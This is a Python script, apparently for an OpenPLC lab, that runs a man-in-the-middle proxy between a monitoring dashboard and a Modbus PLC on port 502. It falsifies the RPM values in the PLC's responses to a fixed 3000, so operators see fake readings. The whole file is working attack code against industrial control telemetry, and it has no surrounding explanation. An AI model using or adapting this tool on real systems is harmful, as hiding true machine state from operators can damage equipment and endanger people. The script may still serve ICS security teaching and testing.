import socket
import threading

LISTEN_HOST = '0.0.0.0'
LISTEN_PORT = 5020
PLC_IP      = '192.168.56.10'
PLC_PORT    = 502
FAKE_RPM    = 3000

def falsify(data):
    payload = bytearray(data)
    if len(payload) > 10:
        real_rpm = (payload[9] << 8) + payload[10]
        if real_rpm != FAKE_RPM and real_rpm > 0:
            payload[9]  = (FAKE_RPM >> 8) & 0xFF
            payload[10] = FAKE_RPM & 0xFF
            print(f'[MITM] Falsified RPM: {real_rpm} → {FAKE_RPM}')
    return bytes(payload)

def handle_client(client_sock):
    plc_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    plc_sock.connect((PLC_IP, PLC_PORT))

    def forward(src, dst, modify=False):
        while True:
            try:
                data = src.recv(4096)
                if not data:
                    break
                if modify:
                    data = falsify(data)
                dst.sendall(data)
            except:
                break
        src.close()
        dst.close()

    t1 = threading.Thread(target=forward, args=(client_sock, plc_sock, False))
    t2 = threading.Thread(target=forward, args=(plc_sock, client_sock, True))
    t1.start()
    t2.start()

server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
server.bind((LISTEN_HOST, LISTEN_PORT))
server.listen(5)
print(f'[MITM Proxy] Listening on port {LISTEN_PORT}')
print(f'[MITM Proxy] Forwarding to OpenPLC @ {PLC_IP}:{PLC_PORT}')
print(f'[MITM Proxy] Falsifying RPM → {FAKE_RPM}')

while True:
    client_sock, addr = server.accept()
    print(f'[+] Dashboard connected: {addr}')
    threading.Thread(target=handle_client, args=(client_sock,)).start()